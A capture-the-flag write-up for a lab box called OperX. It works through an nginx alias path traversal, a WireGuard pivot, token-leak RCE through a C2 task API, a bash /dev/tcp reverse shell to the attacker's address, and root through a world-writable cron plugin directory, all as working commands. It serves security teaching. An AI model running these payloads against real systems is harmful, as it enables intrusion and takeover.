![cover](images/operx/cover.jpg)

## Overview

<strong>Difficulty:</strong> Hard | <strong>OS:</strong> Linux | <strong>Points:</strong> 20

OperX has two stages. The outside is a NetWatch DoH box with one HTTPS port and an nginx alias traversal that reads files outside the intended root. A config file and a WireGuard operator profile come out of it, which puts us inside 10.250.40.0/24. The internal .1 runs the OperX C2 teamserver. A debug endpoint leaks the beacon token, the task API runs commands as red-op, and the teamserver plugins directory is world writable and executed by root every minute.

## Recon

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.102.214
PORT    STATE SERVICE
443/tcp open  https
```

<strong>Download:</strong> [task_rce.sh](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/operx/task_rce.sh)

One port. TLS on 443 serves a DoH front end. The certificate and page identify NetWatch. There is no other external surface, so the web root is the only place to look.

## Foothold: alias traversal into the DoH config

The /metrics location is aliased to a directory, and the location and alias disagree on the trailing slash. That mismatch is a path traversal. The relative form works because the traversal resolves inside the alias parent. The absolute form does not, it 404s:

```bash
$ curl -sk --path-as-is "https://10.10.102.214/metrics../"
$ curl -sk --path-as-is "https://10.10.102.214/metrics../config/doh-server.conf"
$ curl -sk --path-as-is "https://10.10.102.214/metrics../vpn/operator1.conf" -o operator1.conf
```

The first request returns a directory index with config and vpn inside. The second returns the DoH server config. The third saves a WireGuard operator profile. The files sit under /opt/doh-server on the box, which is the parent the alias points at. One practical note: use --path-as-is, otherwise curl normalizes the ../ away before the request leaves.

## The WireGuard pivot

The stolen profile is a working VPN peer. wg-quick rejects dashed config filenames, so copy it to /etc/wireguard under a plain name first:

```bash
$ sudo cp operator1.conf /etc/wireguard/operator1.conf
$ sudo wg-quick up operator1
```

The interface comes up as 10.250.40.2, with 10.250.40.0/24 routed into the tunnel and the endpoint on the box at port 51820. The filename says operator, and the tunnel puts us on the same segment as the teamserver. We are inside now.

## Enumeration: the internal scan

Nested WireGuard tunnels silently drop high-rate scan packets, and this is the main gotcha of the box. A fast full scan reports only 22 and 443. Slow the scan down and the C2 port appears:

```bash
$ nmap -Pn -p- --min-rate 400 --max-retries 3 10.250.40.1
PORT     STATE SERVICE
22/tcp   open  ssh
443/tcp  open  https
40056/tcp open  unknown
```

Port 40056 is the OperX C2 teamserver. It runs as root, PID 1, as a Flask app. The internal SSH and HTTPS ports were not the path. The C2 API was.

## Foothold: RCE through the C2 task API

The teamserver has a debug route that lists sessions and leaks the beacon token for session 1:

```bash
$ curl -s http://10.250.40.1:40056/debug/sessions
eabe886c94dad8b2ed49914400019bfa669d551090f67fbc53bbed8fc3cdeb23
```

Session 1 is red-op@op-jumpbox. The debug route itself needs no auth, and the leaked token is the only check on the task API. The API takes the token in X-Operator-Token and a command in JSON. We start with id to confirm the execution context, then push a reverse shell to our VPN address:

```bash
$ curl -s http://10.250.40.1:40056/session/1/task \
  -H "X-Operator-Token: eabe886c94dad8b2ed49914400019bfa669d551090f67fbc53bbed8fc3cdeb23" \
  -H "Content-Type: application/json" -d '{"cmd":"id"}'
$ nc -lvnp 4444
$ curl -s http://10.250.40.1:40056/session/1/task \
  -H "X-Operator-Token: eabe886c94dad8b2ed49914400019bfa669d551090f67fbc53bbed8fc3cdeb23" \
  -H "Content-Type: application/json" \
  -d '{"cmd":"bash -c \"bash -i >& /dev/tcp/10.250.40.2:4444 0>&1\""}'
```

The id task comes back in the API response and runs in the red-op context. The reverse shell lands on the listener as red-op. Upgrade it before touching files:

```bash
$ python3 -c 'import pty; pty.spawn("/bin/bash")'
$ # Ctrl-Z, then on our side: stty raw -echo, fg
red-op@op-jumpbox:~$ cat user.txt
nestcon{operx_user_7684af15c1c1}
```

## Privilege Escalation: the plugin cron

The teamserver root cron executes every Python file in /opt/teamserver/plugins every minute. The directory is world writable. The runner is /opt/teamserver/scripts/run_plugins.py, an importlib exec_module loop. exec_module runs the body of every file, so any .py dropped there runs as root. No race, no special filename, just wait for the tick:

```bash
$ cat > /opt/teamserver/plugins/r00t.py << 'PYEOF'
import subprocess
subprocess.run("cp /root/root.txt /tmp/rf; chmod 777 /tmp/rf", shell=True)
PYEOF
$ sleep 65
$ cat /tmp/rf
nestcon{operx_root_26df5aaadd55}
```

<strong>Download:</strong> [r00t.py](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/operx/r00t.py)

If reading the flag from /tmp is enough, that is the whole privesc. The same plugin can also make bash SUID, os.chmod("/bin/bash", 0o4755), then /bin/bash -p for an interactive root shell. There is also an HTTP install endpoint, POST /operator/plugin/install, keyed by X-Op-Key nw-ops-dev-2025-CHANGEME from teamserver.conf. That config also holds database credentials, ts_user / Ts@2025!ops on 127.0.0.1:5432, so the C2 schema is readable once root is in hand.

One operational gotcha: the box can go dark platform side. If the spawn stops answering, retry the spawn instead of assuming the box is down.

## Attack chain

```bash
Nmap -> 443 NetWatch DoH
  |
  v
/metrics../ alias traversal (relative form) -> doh-server.conf + vpn/operator1.conf
  |
  v
wg-quick up -> 10.250.40.2 inside 10.250.40.0/24
  |
  v
slow scan 10.250.40.1 -> :40056 OperX C2 teamserver (Flask, root)
  |
  v
/debug/sessions leaks the beacon token
  |
  v
POST /session/1/task with X-Operator-Token -> RCE as red-op -> user flag
  |
  v
/opt/teamserver/plugins world-writable + root cron run_plugins.py
  |
  v
r00t.py -> root -> root flag
```
